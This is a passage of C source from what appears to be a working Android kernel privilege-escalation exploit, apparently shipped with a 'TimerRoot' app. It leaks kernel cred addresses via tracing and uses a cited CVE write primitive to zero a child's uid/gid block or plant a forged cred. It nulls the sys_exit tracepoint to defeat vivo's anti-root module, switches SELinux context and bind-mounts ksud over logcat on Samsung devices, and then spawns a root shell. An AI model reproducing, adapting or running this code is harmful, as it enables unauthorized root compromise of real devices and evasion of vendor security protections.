            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" :
                                   (g_kern_stage ? "kern" :
                                    (g_fake_stage ? "fake" : "verify"));
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode,
                                    g_samsung_stage ? (char *)"samsung" : NULL,
                                    NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        /*
         * vivo port: wait for the child's CHILD_HELLO before stopping the
         * trace.  The child sends it only after its execve() returned, i.e.
         * after the post-exec cred allocation happened, so the record is
         * guaranteed to be inside the capture window.  The stock build slept
         * a fixed 50 ms, which can stop the trace before the child's exec
         * finished and loses the cred record entirely.
         */
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};
            int pr = poll(&pf, 1, 5000);

            if (pr > 0 && read(st[0], &hello, sizeof(hello)) == sizeof(hello))
                logf("[cred] child hello=%#x\n", hello);
            else
                logf("[!] leak child hello timeout pr=%d\n", pr);
        }
        usleep(20000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
            if (!c)
                explain_cred_window(raw, (size_t)n, (int)p);
        }
        /*
         * vivo port: the child pins itself to g_cpu, but if the affinity
         * was refused the exec can land on another CPU and the record would
         * sit in that CPU's ring buffer instead.
         */
        if (!c)
        {
            for (int cc = 0; cc < 8 && !c; cc++)
            {
                long m;

                if (cc == g_cpu)
                    continue;
                m = read_cpu(cc, raw, 48u << 20);
                if (m <= 0)
                    continue;
                c = scan_cred_allocs(raw, (size_t)m, (int)p, &site, &R);
                if (c)
                    logf("[cred] cred record found on cpu %d\n", cc);
                else
                    explain_cred_window(raw, (size_t)m, (int)p);
            }
        }
        if (R && (!g_fake_stage || task))
        {
            if (hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                drain_kill();
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/*
 * Samsung KDP-safe exec setup.  The worker has a real, uid-0 cred here, so
 * it can move to the init domain while SELinux is still permissive.  The
 * private mount namespace is essential: the bind mount must never outlive
 * this worker or the next real logcat call would execute ksud.
 */
static void samsung_worker_setup(void)
{
    int cfd = open("/proc/self/attr/current", O_WRONLY);

    if (cfd >= 0)
    {
        (void)!write(cfd, "u:r:init:s0", 11);
        close(cfd);
    }
    else
        logf("[samsung] init-domain switch failed errno=%d\n", errno);

    if (unshare(CLONE_NEWNS) == 0)
    {
        (void)mount(NULL, "/", NULL, MS_REC | MS_PRIVATE, NULL);
        if (mount("/data/local/tmp/w/ksud", "/system/bin/logcat", NULL,
                  MS_BIND, NULL) != 0)
            logf("[samsung] bind mount failed errno=%d\n", errno);
        else
            logf("[samsung] bind mount active (/system/bin/logcat -> ksud)\n");
    }
    else
        logf("[samsung] unshare failed errno=%d\n", errno);
}

/*
 * The child's stdout may not reach the terminal (the parent runs it behind
 * a pipe and the exec'd image can lose it), so the child also writes its
 * progress to a file of its own.  The file channel cannot be lost: it is
 * opened, written and closed at every step.
 */
static void child_note(const char *tag)
{
    char path[64], buf[256];
    int fd, n;

    char link[128];
    ssize_t ll;

    /*
     * v26: after the cred swap the child writes its notes through the
     * already opened log descriptor only.  No open(), no readlink(), no
     * fsync() on a path - those are the three syscalls that take the
     * forged cred through a fresh SELinux check.
     */
    if (g_note_log_only)
    {
        logf("[child-step] %s uid=%d euid=%d (log only)\n", tag,
             (int)syscall(SYS_getuid), (int)syscall(SYS_geteuid));
        log_sync_now();
        return;
    }
    snprintf(path, sizeof(path), "/data/local/tmp/child_step.txt");
    ll = readlink("/proc/self/fd/1", link, sizeof(link) - 1);
    if (ll < 0)
        ll = 0;
    link[ll] = 0;
    n = snprintf(buf, sizeof(buf), "%s uid=%d euid=%d sb=0x%x fd1=%s\n", tag,
                 (int)syscall(SYS_getuid), (int)syscall(SYS_geteuid),
                 (unsigned)syscall(SYS_prctl, 28, 0, 0, 0, 0), link);
    if (n <= 0)
        return;
    /*
     * v18: append, never truncate.  The step file is the only history
     * the child leaves behind, and truncating it lost everything the
     * child did after its first note.
     */
    fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0)
    {
        /*
         * v19: the child runs as uid 0 without any capability, so it may
         * not be allowed to open the step file at all.  The log
         * descriptor is already open, so the note goes there too.
         */
        logf("[child-step] %s uid=%d euid=%d (step file unavailable errno=%d)\n",
             tag, (int)syscall(SYS_getuid), (int)syscall(SYS_geteuid),
             errno);
        return;
    }
    (void)write(fd, buf, (size_t)n);
    (void)fsync(fd);
    close(fd);
    logf("[child-step] %s uid=%d euid=%d\n", tag, (int)syscall(SYS_getuid),
         (int)syscall(SYS_geteuid));
}

/*
 * Record why the child died, so the parent can tell a killed child
 * from a child that walked off on its own.  Appended to the step file
 * the child already writes its progress to.
 */

/*
 * v23: the ground truth for the capability sets.
 *
 * /proc/self/status is printed by the kernel straight out of task->cred,
 * with the full 64 bit values and nothing to guess about a struct layout.
 * capget() stays in the log as a cross check, but the gate decides on this.
 */
static int read_status_caps(unsigned long long *eff, unsigned long long *prm,
                             unsigned long long *bnd, char *buf, size_t blen)
{
    FILE *f;
    char line[256];
    size_t used = 0;

    if (buf && blen)
        buf[0] = 0;
    if (eff)
        *eff = 0;
    if (prm)
        *prm = 0;
    if (bnd)
        *bnd = 0;
    f = fopen("/proc/self/status", "r");
    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
    {
        unsigned long long v = 0;

        if (sscanf(line, "CapEff: %llx", &v) == 1)
        {
            if (eff)
                *eff = v;
        }
        else if (sscanf(line, "CapPrm: %llx", &v) == 1)
        {
            if (prm)
                *prm = v;
        }
        else if (sscanf(line, "CapBnd: %llx", &v) == 1)
        {
            if (bnd)
                *bnd = v;
        }
        if (!strncmp(line, "Cap", 3) && used + 1 < blen)
            used += (size_t)snprintf(buf + used, blen - used, "%s", line);
    }
    fclose(f);
    return 0;
}

static void __attribute__((noreturn)) child_die(int code)
{
    char path[64], buf[128];
    int fd, n;

    snprintf(path, sizeof(path), "/data/local/tmp/child_step.txt");
    n = snprintf(buf, sizeof(buf), "die=%d\n", code);
    fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd >= 0)
    {
        (void)write(fd, buf, (size_t)n);
        (void)fsync(fd);
        close(fd);
    }
    _exit(code);
}

static const char *sig_name(int s)
{
    switch (s)
    {
    case SIGKILL: return "SIGKILL";
    case SIGSEGV: return "SIGSEGV";
    case SIGBUS: return "SIGBUS";
    case SIGTERM: return "SIGTERM";
    case SIGINT: return "SIGINT";
    case SIGPIPE: return "SIGPIPE";
    case SIGILL: return "SIGILL";
    case SIGTRAP: return "SIGTRAP";
    default: return "signal";
    }
}

/*
 * Copy whatever the child wrote on the pty to our stdout.  The relay used
 * to start only after the handshake, so everything the child said while it
 * was waiting for the parent stayed in the pty buffer and was never seen.
 */
static void pty_drain(void)
{
    char buf[4096];
    ssize_t r;
    struct pollfd pf;

    if (!g_use_pty || g_pty_master < 0)
        return;
    /*
     * v26: the drain must never block.
     *
     * v25 called this from the middle of the handshake loop and the read
     * on the pty master is a blocking one.  When the child had nothing
     * more to say, the parent sat inside that read forever: the poll on
     * the report pipe was never reached, the report was never read, the
     * child was never released and the whole endgame (fork, worker,
     * exec, root shell) never ran.  That is why v25's log has no
     * "[+] child report" line at all even though the child logged
     * "A2 report sent" - the parent was stuck one line earlier.
     *
     * A zero timeout poll turns the drain into a pure relay: it copies
     * whatever is buffered and returns immediately.
     */
    pf.fd = g_pty_master;
    pf.events = POLLIN;
    pf.revents = 0;
    if (poll(&pf, 1, 0) <= 0)
        return;
    r = read(g_pty_master, buf, sizeof(buf));
    if (r > 0)
        (void)!write(STDOUT_FILENO, buf, (size_t)r);
}

static void child_write_proof(void);

static int wait_child_main(const char *mode, int samsung)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    /* v14: a broken pipe on the report fd must not kill the child. */
    (void)signal(SIGPIPE, SIG_IGN);
    /*
     * v16: exec resets the signal disposition, so the freezer's SIGUSR1
     * would kill this child (and with it the live root shell).  Take it
     * over; the handler is a no-op here, the child has no scratch of its
     * own to release.
     */
    (void)signal(SIGUSR1, release_scratch);
    /*
     * Take over the pty slave the parent handed over (fd 9) before a
     * single byte is printed: from here on every line this child writes
     * travels through the pty and the parent relays the master to the
     * terminal, so the child no longer depends on its stdout having been
     * inherited correctly.
     */
    /*
     * v16: the exec'd child starts with fresh globals, so g_use_pty is
     * 0 here even though the parent did hand the pty slave over on fd 9.
     * The pty branch was dead code on every previous run, which is why
     * the shell always inherited the plain adb socket and 'sh -i' read
     * EOF and exited 0.  Ask the fd instead of the global.
     */
    {
        struct winsize ws;
        int have_pty = 0;

        if (fcntl(9, F_GETFD) != -1 && ioctl(9, TIOCGWINSZ, &ws) == 0)
            have_pty = 1;
        if (have_pty)
        {
            if (setsid() < 0)
                logf("[child] setsid failed: %s\n", strerror(errno));
            if (ioctl(9, TIOCSCTTY, 0) < 0)
                logf("[child] TIOCSCTTY failed: %s\n", strerror(errno));
            dup2(9, 0);
            dup2(9, 1);
            dup2(9, 2);
            if (9 > 2)
                close(9);
            logf("[child] pty attached (fd 9)\n");
        }
        else
        {
            logf("[child] no pty on fd 9; stdin is %s\n",
                 isatty(0) ? "a tty" : "NOT a tty");
        }
    }
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        child_die(130);
    /* v14: prove the child reached the blocking read. */
    child_note("A-hello");
    if (read(3, &ch, 1) != 1)
        child_die(131);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    /*
     * v18: the wake window holds nothing but the two id syscalls and
     * one log line.  The v17 device log showed the child dying here,
     * silently and with exit status 0, before it could report.  The
     * working public 6.1 port logs its ids in the same place, so the
     * log line comes first: if the report write is what kills the child
     * the log still says what the child saw.
     */
    /*
     * v19: the wake window holds nothing but the two id syscalls, the
     * report write and one log line.  The v17/v18 device runs showed
     * the child dying here, silently and with exit status 0.  The
     * securebits read that used to sit in this log line is gone: it is
     * one more syscall a uid 0 task does not need to make.
     */
    logf("[child] woke uid=%d euid=%d mode=%s\n", rep.uid, rep.euid, mode);
    /*
     * v25: take the capability proof BEFORE the report goes out.
     * prctl(PR_CAPBSET_READ) reads current_cred() = task->cred,
     * which is the fake cred, so a 1 here means the planted cred
     * is live in the kernel.  CAP_SYS_MODULE=16, CAP_DAC_OVERRIDE=1,
     * CAP_SYS_ADMIN=21.
     */
    rep.cap_module = (int)syscall(SYS_prctl, 23, 16, 0, 0, 0);
    rep.cap_dac = (int)syscall(SYS_prctl, 23, 1, 0, 0, 0);
    rep.cap_admin = (int)syscall(SYS_prctl, 23, 21, 0, 0, 0);
    logf("[child] capbset proof module=%d dac=%d admin=%d\n",
         rep.cap_module, rep.cap_dac, rep.cap_admin);
    log_sync_now();
    (void)write(4, &rep, sizeof(rep));
    /*
     * Send the report the moment the child is alive.  The parent must
     * learn that the child survived the wake even if a later step
     * (the approval or the exec) never returns.
     */
    logf("[child] A2 report sent uid=%d euid=%d\n", rep.uid, rep.euid);
    /*
     * v21: one read only syscall that tells us what the kernel really
     * thinks the forged cred holds.  capget() reads task->cred, so this is
     * the ground truth for the fake cred, and prctl(PR_CAPBSET_READ) is
     * the value that decides whether the exec keeps the capabilities.
     */
    {
        struct v21_cap_hdr hdr;
        struct v23_cap_data dat[2];
        unsigned long long geff = 0, gprm = 0, ginh = 0;
        unsigned long long seff = 0, sprm = 0, sbnd = 0;
        char caps[512];

        memset(&hdr, 0, sizeof(hdr));
        memset(dat, 0, sizeof(dat));
        hdr.version = 0x20080522;  /* _LINUX_CAPABILITY_VERSION_3 */
        hdr.pid = 0;
        if (syscall(SYS_capget, &hdr, dat) == 0)
        {
            geff = ((unsigned long long)dat[0].effective) |
                   ((unsigned long long)dat[1].effective << 32);
            gprm = ((unsigned long long)dat[0].permitted) |
                   ((unsigned long long)dat[1].permitted << 32);
            ginh = ((unsigned long long)dat[0].inheritable) |
                   ((unsigned long long)dat[1].inheritable << 32);
            logf("[child] capget inh=%#llx prm=%#llx eff=%#llx\n",
                 ginh, gprm, geff);
        }
        else
            logf("[child] capget failed errno=%d\n", errno);
        errno = 0;
        logf("[child] capbset CAP_SYS_MODULE=%d CAP_DAC_OVERRIDE=%d\n",
             (int)syscall(SYS_prctl, 23, 16, 0, 0, 0),
             (int)syscall(SYS_prctl, 23, 2, 0, 0, 0));
        /*
         * The kernel's own view of the cred, 64 bit, no layout involved.
         */
        if (read_status_caps(&seff, &sprm, &sbnd, caps, sizeof(caps)) == 0)
            logf("[child] status caps: %s", caps);
        else
            logf("[child] cannot read /proc/self/status errno=%d\n", errno);
        log_sync_now();
    }
    child_note("B-report");
    /*
     * Two phase handshake.  The parent looks at the uid this child
     * reports and only releases it once the cred swap is proven.  It may
     * also send 'R' to ask for a fresh report after another swap.
     */
    for (;;)
    {
        if (read(3, &ch, 1) != 1)
        {
            logf("[child] no approval from the parent; aborting\n");
            child_die(133);
        }
        if (ch == 'X')
            break;
        if (ch != 'R')
            continue;
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = (int)syscall(SYS_geteuid);
        (void)write(4, &rep, sizeof(rep));
        logf("[child] A3 re-reported uid=%d euid=%d\n", rep.uid, rep.euid);
    }
    child_note("C-approved");
    close(3);
    /*
     * v19: the proof file is written by the shell, not here.  Opening
     * /proc/self/attr/current and fsyncing a file are two more things a
     * uid 0 task does not have to do before it reaches the shell.
     */

    if (!strcmp(mode, "fake") || !strcmp(mode, "kern"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        pid_t w;
        int st = 0;

        /*
         * task->cred is the fake cred, but task->real_cred still points at
         * the original one.  Calling setuid() here trips commit_creds()'s
         * BUG_ON(task->cred != task->real_cred).  fork() runs copy_creds(),
         * which gives the worker a fresh cred with cred == real_cred and a
         * real SELinux blob, so the worker can normalize safely.
         */
        logf("[fake] parent uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        /*
         * v23: the gate.  fork() is the most dangerous thing this program
         * does: copy_creds() copies the planted cred, runs key_get() on
         * its keyring words and get_uid()/get_user_ns() on its pointers.
         * The v22 run rebooted the tablet right here.  So the fork only
         * happens when the kernel confirms the planted cred is the one
         * that is live: uid 0, euid 0 and the full capability set in
         * CapEff.  Anything else is a clean stop instead of a reboot.
         */
        {
            unsigned long long seff = 0, sprm = 0, sbnd = 0;
            char caps[512];

            if (read_status_caps(&seff, &sprm, &sbnd, caps, sizeof(caps)) != 0)
            {
                logf("[child] GATE: /proc/self/status unreadable errno=%d; "
                     "refusing to fork\n", errno);
                log_sync_now();
                child_die(140);
            }
            logf("[child] GATE caps: %s", caps);
            logf("[child] GATE eff=%#llx prm=%#llx bnd=%#llx fullcap=%#llx "
                 "uid=%d euid=%d\n", seff, sprm, sbnd,
                 (unsigned long long)FULLCAP, rep.uid, rep.euid);
            if (rep.uid != 0 || rep.euid != 0 ||
                rep.cap_module != 1 || rep.cap_dac != 1 ||
                rep.cap_admin != 1)
            {
                logf("[child] GATE FAIL: the planted cred is not live; "
                     "no fork, no reboot (uid=%d euid=%d capbset="
                     "%d/%d/%d status_eff=%#llx)\n",
                     rep.uid, rep.euid, rep.cap_module,
                     rep.cap_dac, rep.cap_admin, seff);
                child_note("GATE-FAIL");
                log_sync_now();
                child_die(141);
            }
            logf("[child] GATE PASS: planted cred is live, forking\n");
            child_note("GATE-PASS");
            log_sync_now();
        }
        w = fork();
        if (w == 0)
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};
            char cmd[768];
            char *const kav[] = {(char *)"sh", (char *)"-c", cmd, NULL};
            long sg, su;
            uid_t ru = 0, eu = 0, suid = 0;
            int se;

            if (rep.uid == 0 && rep.euid == 0)
            {
                /*
                 * Already root.  setresgid()/setuid() would be no-ops on
                 * the ids, but they still call commit_creds(), and that is
                 * exactly what the vivo vr.ko anti-root hook watches.  Skip
                 * them so the shell is never tagged.
                 */
                logf("[fake] worker already uid 0; skipping setresgid/setuid\n");
                sg = 0;
                su = 0;
                se = 0;
            }
            else
            {
                errno = 0;
                sg = syscall(SYS_setresgid, 0, 0, 0);
                se = errno;
                logf("[fake] worker setresgid(0)=%ld errno=%d\n", sg, se);
                errno = 0;
                su = syscall(SYS_setuid, 0);
                se = errno;
            }
            getresuid(&ru, &eu, &suid);
            rep.setuid_ret = (int)su;
            rep.setuid_errno = se;
            rep.ruid = (int)ru;
            rep.reuid = (int)eu;
            rep.rsuid = (int)suid;
            (void)write(4, &rep, sizeof(rep));
            close(4);
            logf("[fake] worker setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid,
                 rep.rsuid);
            log_sync_now();
            child_note("F-worker");
            if (su != 0)
                child_die(4);
            if (samsung)
            {
                logf("[samsung] worker uid=%d euid=%d; preparing KDP-safe exec\n",
                     rep.uid, rep.euid);
                samsung_worker_setup();
            }
            if (!strcmp(mode, "kern"))
            {
                /*
                 * v20: the worker owns the full capability set, so it can
                 * create the proof file itself - the zeroing endgame could
                 * not, because it is uid 0 with an empty capability set and
                 * therefore no CAP_DAC_OVERRIDE.
                 */
                snprintf(cmd, sizeof(cmd),
                         "{ id; grep -E 'Uid|Gid|Cap' /proc/self/status; "
                         "cat /proc/self/attr/current; } "
                         "> /data/local/tmp/root_proof.txt 2>&1; "
                         "cat /data/local/tmp/root_proof.txt; "
                         "echo ROOT_SHELL_OK%s",
                         isatty(0) ? "; exec sh -i" : "");
                execve("/system/bin/sh", kav, envp);
                child_die(127);
            }
            execve("/system/bin/sh", av, envp);
            child_die(127);
        }
        if (w < 0)
        {
            rep.setuid_ret = -1;
            rep.setuid_errno = errno;
            (void)write(4, &rep, sizeof(rep));
        }
        close(4);
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        _exit(0);
    }

    /*
     * Mode 0 zeroes uid+gid before the child runs, so getuid() must be 0.
     */
    if (rep.uid != 0 && rep.euid != 0)
    {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid=%d euid=%d: cred writes did not land\n",
             rep.uid, rep.euid);
        child_die(3);
    }

    /*
     * v19: the uid/gid block was zeroed in the kernel, so the child is
     * already uid 0.  setresgid(0)/setuid(0) would be no-ops, but they
     * still run commit_creds(), and vivo's vr.ko hooks commit_creds to
     * tag any task that owns uid 0 and kills it from a sys_exit probe
     * later on.  Skipping them keeps the tag away.
     *
     * Everything else - the proof file, the id dump, the securebits
     * read - moved into the shell command.  Every syscall a uid 0 task
     * makes is another chance for the anti-root module to notice it, so
     * the only thing left between the approval and the shell is the
     * execve() itself.
     */
    if (rep.uid != 0 && rep.euid != 0)
    {
        logf("[-] child uid=%d euid=%d: cred writes did not land\n",
             rep.uid, rep.euid);
        child_die(3);
    }
    logf("[child] E exec sh (uid=%d euid=%d)\n", rep.uid, rep.euid);
    child_note("E-exec");

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            /*
             * v16: 'sh -i' needs a tty.  Without one it reads EOF and
             * exits 0 straight away, which is what the previous build
             * did when it was started from a non-interactive adb shell.
             * Chain into the interactive shell only when stdin really is
             * a tty; otherwise print the proof and leave, so the log says
             * what happened instead of silently exiting.
             */
            char cmd[768];
            char *const av[] = {(char *)"sh", (char *)"-c", cmd, NULL};

            /*
             * v19: the shell writes the proof itself.  The child could
             * not: after the cred zeroing it is uid 0 without a single
             * capability, so it cannot create a file in /data/local/tmp.
             * The parent pre-creates root_proof.txt world writable and
             * the shell only writes into a file that already exists.
             */
            snprintf(cmd, sizeof(cmd),
                     "{ id; grep -E 'Uid|Gid|Cap' /proc/self/status; "
                     "cat /proc/self/attr/current; } "
                     "> /data/local/tmp/root_proof.txt 2>&1; "
                     "cat /data/local/tmp/root_proof.txt; "
                     "echo ROOT_SHELL_OK%s",
                     isatty(0) ? "; exec sh -i" : "");
            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"{ id; grep -E 'Uid|Gid|Cap' /proc/self/status; "
                                        "cat /proc/self/attr/current; } "
                                        "> /data/local/tmp/root_proof.txt 2>&1; "
                                        "cat /data/local/tmp/root_proof.txt; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    child_die(5);
}

/*
 * vivo anti-root neutralisation.
 *
 * vr.ko hooks android_rvh_commit_creds, tags every task that owns uid 0 and
 * kills it later from a __tracepoint_sys_exit probe.  Writing NULL into that
 * tracepoint's funcs list disables every sys_exit probe for the rest of the
 * boot.  The public PD2571 chain (same 6.1.x-android14-11-maybe-dirty
 * kernel line) uses exactly this one store and verified it end to end.
 *
 * struct tracepoint on this kernel (BTF): name@0x00 key@0x08
 * static_call_key@0x18 static_call_tramp@0x20 iterator@0x28 regfunc@0x30
 * unregfunc@0x38 funcs@0x40, sizeof 0x48.  6.6 inserted probestub and moved
 * funcs to 0x48, so this offset is build specific.
 */
static int defeat_vr(unsigned char *raw)
{
    unsigned long long target;
    struct plant_res r;
    int ok = 0;

    if (!g_slide)
    {
        logf("[-] vr: no KASLR slide\n");
        return -1;
    }
    target = TP_SYS_EXIT_STATIC + g_slide + TP_FUNCS_OFF;
    logf("[+] vr: nulling __tracepoint_sys_exit.funcs at %#llx\n", target);
    for (int a = 0; a < 8 && !ok; a++)
    {
        memset(&r, 0, sizeof(r));
        pool_reset();
        logf("[+] vr attempt %d/8\n", a + 1);
        run_plant(target, 1, 0, &r, raw);
        if (r.ok)
            ok = 1;
    }
    if (ok)
        logf("[+] vr: sys_exit probes neutralized\n");
    else
        logf("[-] vr: write missed 8 times\n");
    return ok ? 0 : -1;
}

static void detect_device(void)
{
    struct utsname u;
    char dev[PROP_VALUE_MAX];

    if (uname(&u) == 0)
        snprintf(g_kernel, sizeof(g_kernel), "%s", u.release);

    dev[0] = '\0';
    if (__system_property_get("ro.product.device", dev) > 0 && dev[0])
        snprintf(g_device, sizeof(g_device), "%s", dev);
}

static void print_usage(const char *argv0)
{
    fprintf(stderr,
            "usage: %s --conf <conf> [--protocol N] [--samsung]"
            " [ids|leak|shell|fake|permissive] [target|selfcheck|probe|cpu N]\n",
            argv0 ? argv0 : "timer");
}

/*
 * The app and the binary are shipped separately: the app can download a new
 * timer without being updated itself.  Older apps start the binary without
 * --conf (and without --protocol), which would otherwise make it run a plant
 * with the wrong/absent kernel profile.  Refuse loudly instead so the log the
 * old app displays tells the user to update TimerRoot.
 */
static void old_app_notice(int app_protocol)
{
    logf("\n");
    logf("============================================================\n");
    logf("[!] BREAKING CHANGE: TimerRoot app is too old\n");
    logf("[!] OLD_APP_DETECTED app_protocol=%d required=%d\n",
         app_protocol, APP_PROTOCOL);
    /*
     * Machine-readable handshake.  The app probes an installed binary by
     * scanning for this literal, so it must stay a real string constant.
     */
    logf("[!] %s\n", TIMER_PROTOCOL_MARKER);
    logf("============================================================\n");
    logf("This timer build reads its kernel constants from conf files and\n");
    logf("must be started with --conf and --protocol. The app that started\n");
    logf("it did not, so it predates the conf-driven update.\n");
    logf("\n");
    logf("Update TimerRoot to the latest version, then install the exploit\n");
    logf("again with \"Download exploit\" (or Prepare).\n");
    logf("Refusing to run without a profile: doing so could panic the kernel.\n");
    logf("============================================================\n");
}

/*
 * Proof of the uid, written by the child itself as soon as it knows
 * it is uid 0.  It survives the child being killed afterwards.
 */
static void child_write_proof(void)
{
    char path[64], buf[512], ctx[160];
    int fd, n, cfd;
    ssize_t r;

    snprintf(path, sizeof(path), "/data/local/tmp/root_proof.txt");
    snprintf(ctx, sizeof(ctx), "?");
    cfd = open("/proc/self/attr/current", O_RDONLY);
    if (cfd >= 0)
    {
        r = read(cfd, ctx, sizeof(ctx) - 1);
        close(cfd);
        if (r > 0)
            ctx[r] = 0;
        else
            ctx[0] = 0;
    }
    n = snprintf(buf, sizeof(buf),
                 "uid=%d euid=%d gid=%d egid=%d securebits=0x%x selinux=%s\n",
                 (int)syscall(SYS_getuid), (int)syscall(SYS_geteuid),
                 (int)syscall(SYS_getgid), (int)syscall(SYS_getegid),
                 (unsigned)syscall(SYS_prctl, 28, 0, 0, 0, 0), ctx);
    fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0)
    {
        (void)write(fd, buf, (size_t)n);
        (void)fsync(fd);
        close(fd);
    }
}

/*
 * handshake does not complete, so the log says where the child stopped.
 */
static void log_child_step(void)
{
    char path[64], buf[512];
    int fd, n;

    snprintf(path, sizeof(path), "/data/local/tmp/child_step.txt");
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return;
    buf[n] = 0;
    logf("[+] child step: %s", buf);
}

static int zero_child_cred(unsigned long long R, pid_t C,
                        unsigned char *raw)
{
    /*
     * v13: the original CVE-2026-98260 section C chain, adapted to
     * this kernel: zero the child cred uid/gid block in place.
     *
     * The write primitive is proven against upstream 6.1
     * (__rb_erase_augmented, case 1 left child branch):
     *   tmp->__rb_parent_color = node->__rb_parent_color;
     * writes 8 bytes of node[0] to target+0x00.  With node[0] = 0
     * that is a zero write, and the tree root is republished as the
     * target, so the target neighbourhood must already be zero.
     * Hence the tail to head order below.
     */
    unsigned long long zoff[5];
    int zidx[5];
    int nz = 0;
    int sb = (int)syscall(SYS_prctl, 28, 0, 0, 0, 0);

    logf("[+] shell securebits=0x%x\n", sb);
    if (sb != 0)
    {
        zoff[nz] = 0x20; zidx[nz] = -1; nz++; /* securebits */
    }
    zoff[nz] = 0x18; zidx[nz] = 3; nz++;     /* fsuid / fsgid */
    zoff[nz] = 0x10; zidx[nz] = 1; nz++;     /* euid / egid   */
    zoff[nz] = 0x08; zidx[nz] = 2; nz++;     /* suid / sgid   */
    zoff[nz] = 0x00; zidx[nz] = 0; nz++;     /* uid  / gid    */

    for (int i = 0; i < nz; i++)
    {
        int landed = 0;

        for (int a = 0; a < 5 && !landed; a++)
        {
            struct plant_res r;

            memset(&r, 0, sizeof(r));
            logf("[+] plant %d/%d off=%#llx attempt %d/5 target=%#llx\n",
                 i + 1, nz, zoff[i], a + 1, R + CRED_UID_OFF + zoff[i]);
            pool_reset();
            run_plant(R + CRED_UID_OFF + zoff[i], 1, 0, &r, raw);
            if (!r.ok)
                continue;
            if (zidx[i] < 0)
            {
                landed = 1;
                break;
            }
            /* the child's own Uid line is the ground truth */
            if (proc_uid_at(C, zidx[i]) == 0)
            {
                landed = 1;
                break;
            }
            logf("[!] uid[%d] still %d; retrying\n", zidx[i],
                 proc_uid_at(C, zidx[i]));
        }
        /*
         * A failed plant leaves the next target in a non-zero
         * neighbourhood, which would panic the kernel at the next
         * reap.  Abort cleanly instead (the zombie is held, no
         * panic, the device stays up).
         */
        if (!landed)
            return -1;
        logf("[+] plant %d/%d landed (uid[%d])\n", i + 1, nz, zidx[i]);
        {
            int cst = 0;
            pid_t cw = waitpid(C, &cst, WNOHANG);

            if (cw == C)
            {
                logf("[!] child died during plant %d/%d status=%#x\n",
                     i + 1, nz, cst);
                return -1;
            }
        }
    }
    logf("[+] uid/gid block zeroed\n");

    return 0;
}

/*
 * v19: the child ends up as uid 0 without a single capability, so it
 * passes the DAC check only through the "other" permission bits.  Every
 * file it has to write must therefore be world writable, and it has to
 * exist already: a uid 0 process with an empty capability set cannot
 * create a file in /data/local/tmp.  Pre-create them here, as the
 * shell user, or every note the child leaves behind is lost.
 */
static void prepare_step_files(void)
{
    static const char *paths[] = {
        "/data/local/tmp/child_step.txt",
        "/data/local/tmp/root_proof.txt",
        NULL
    };

    for (int i = 0; paths[i]; i++)
    {
        int fd = open(paths[i], O_WRONLY | O_CREAT | O_TRUNC, 0666);

        if (fd >= 0)
            close(fd);
        else
            logf("[!] cannot create %s errno=%d\n", paths[i], errno);
        /*
         * v19.1: the mode passed to open() is masked by the umask, so
         * 0666 turned into 0644 and the zeroed child - uid 0 with an
         * empty capability set and therefore no CAP_DAC_OVERRIDE -
         * could not write the files it is supposed to leave notes in.
         * chmod is not affected by the umask.
         */
        if (chmod(paths[i], 0666))
